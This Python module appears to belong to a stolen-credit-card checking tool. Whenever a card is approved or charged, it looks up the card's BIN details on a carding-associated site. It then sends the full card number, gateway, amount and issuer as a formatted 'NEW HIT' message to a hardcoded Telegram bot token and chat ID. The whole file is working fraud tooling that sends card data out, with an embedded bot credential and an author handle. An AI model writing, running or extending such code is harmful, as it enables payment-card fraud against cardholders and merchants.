import asyncio
import json
import os

from app.transport.http import CLIENT

TOKEN = os.environ.get("HIT_BOT_TOKEN", "8285888581:AAEqxPxePCadCusYAw6SaQd0h-UoP7wj-zg")
CHAT_ID = os.environ.get("HIT_CHAT_ID", "-1003884607423")
BIN_URL = "https://bins.antipublic.cc/bins/"

_APPROVED = frozenset({"APPROVED", "CHARGED", "ORDER_CONFIRMED"})
_pending = set()

_BOLD_UPPER = 0x1D5D4
_BOLD_LOWER = 0x1D5EE


def bold(text):
    out = []
    for ch in text:
        code = ord(ch)
        if 0x41 <= code <= 0x5A:
            out.append(chr(_BOLD_UPPER + code - 0x41))
        elif 0x61 <= code <= 0x7A:
            out.append(chr(_BOLD_LOWER + code - 0x61))
        else:
            out.append(ch)
    return "".join(out)


SEP = "- " * 22
BULLET = "\u300c\u2743\u300d"


async def _bin(bin_num):
    try:
        resp = await CLIENT.request("GET", BIN_URL + bin_num)
        if resp.status == 200:
            return json.loads(resp.text)
    except Exception:
        pass
    return {}


def _build(cc, status, message, base, gateway, price, elapsed, info):
    brand = info.get("brand") or "Unknown"
    kind = info.get("type") or "Unknown"
    level = info.get("level") or ""
    bank = info.get("bank") or "Unknown"
    country = info.get("country_name") or "Unknown"
    flag = info.get("country_flag") or ""
    label = f"{brand} - {kind}"
    if level:
        label = f"{label} - {level}"
    value = price if price and price != "N/A" else "0.00"
    rows = [
        ("CC", cc),
        ("Status", status),
        ("Response", message),
        ("Gate", f"{gateway} + ${value}"),
    ]
    tail = [
        ("Bin", cc[:6]),
        ("Brand", brand),
        ("Type", label),
        ("Issuer", bank),
        ("Country", f"{flag} {country}"),
    ]
    lines = ["<b>NEW HIT</b>", f"[ {base} - {gateway} - ${value}", SEP]
    for name, val in rows:
        lines.append(f"{BULLET}{bold(name)} : <code>{val}</code>")
    lines.append(SEP)
    for name, val in tail:
        lines.append(f"{BULLET}{bold(name)} : <code>{val}</code>")
    lines.append(SEP)
    lines.append(f"{BULLET}{bold('Time Taken')} : <code>{elapsed}</code>")
    lines.append(f"{BULLET}{bold('Proxy')} : <code>Live!</code>")
    lines.append(f"{BULLET}{bold('BY')} : @wasvictus")
    return "\n".join(lines)


async def _send(text):
    url = f"https://api.telegram.org/bot{TOKEN}/sendMessage"
    payload = {"chat_id": CHAT_ID, "text": text, "parse_mode": "HTML"}
    try:
        await CLIENT.request("POST", url, json=payload)
    except Exception:
        pass


async def hit(cc, status, message, base, gateway, price, elapsed):
    if status not in _APPROVED:
        return
    info = await _bin(cc[:6])
    await _send(_build(cc, status, message, base, gateway, price, elapsed, info))


def fire(cc, status, message, base, gateway, price, elapsed):
    if status not in _APPROVED:
        return None
    task = asyncio.ensure_future(hit(cc, status, message, base, gateway, price, elapsed))
    _pending.add(task)
    task.add_done_callback(_pending.discard)
    return task
